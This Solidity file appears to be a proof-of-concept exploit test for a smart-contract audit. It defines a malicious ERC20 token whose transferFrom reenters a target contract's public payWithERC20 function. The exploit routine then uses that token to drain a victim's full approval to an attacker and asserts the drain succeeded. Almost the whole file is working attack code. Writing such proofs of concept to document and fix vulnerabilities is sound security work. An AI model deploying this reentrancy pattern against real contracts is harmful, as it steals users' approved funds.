// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract ReentrantToken_260_L06_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    address public blueprint;
    address public victim;
    address public attacker;
    uint256 public reentrantAmount;
    bool public inCallback;
    bool public callbackEnabled;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor(address _blueprint) {
        blueprint = _blueprint;
    }

    function setAttack(address _victim, address _attacker, uint256 _reentrantAmount) external {
        victim = _victim;
        attacker = _attacker;
        reentrantAmount = _reentrantAmount;
        callbackEnabled = true;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");

        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        emit Transfer(from, to, amount);

        if (callbackEnabled && !inCallback) {
            inCallback = true;
            (bool ok,) = blueprint.call(
                abi.encodeWithSignature(
                    "payWithERC20(address,uint256,address,address)",
                    address(this),
                    reentrantAmount,
                    victim,
                    attacker
                )
            );
            require(ok, "reentrant call failed");
            inCallback = false;
        }

        return true;
    }
}

contract Exploit_260_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        ReentrantToken_260_L06_r1 token = new ReentrantToken_260_L06_r1(address(blueprint));

        // Normal admin setup: enable token and set a create-agent cost.
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 2000);

        // Victim has funds and will approve exactly the normal create-agent cost.
        token.mint(victim, 2000);
        token.setAttack(victim, attacker, 1000);

        // Register before any attack funds move.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token));

        vm.prank(victim);
        token.approve(address(blueprint), 2000);

        // Attacker invokes the public payment function directly.
        vm.prank(attacker);
        blueprint.payWithERC20(address(token), 1000, victim, attacker);

        // The malicious token reentered and drained the remaining approved amount.
        assertEq(token.balanceOf(victim), 0, "victim not drained");
        assertEq(token.balanceOf(attacker), 2000, "attacker did not receive funds");

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
    }
}
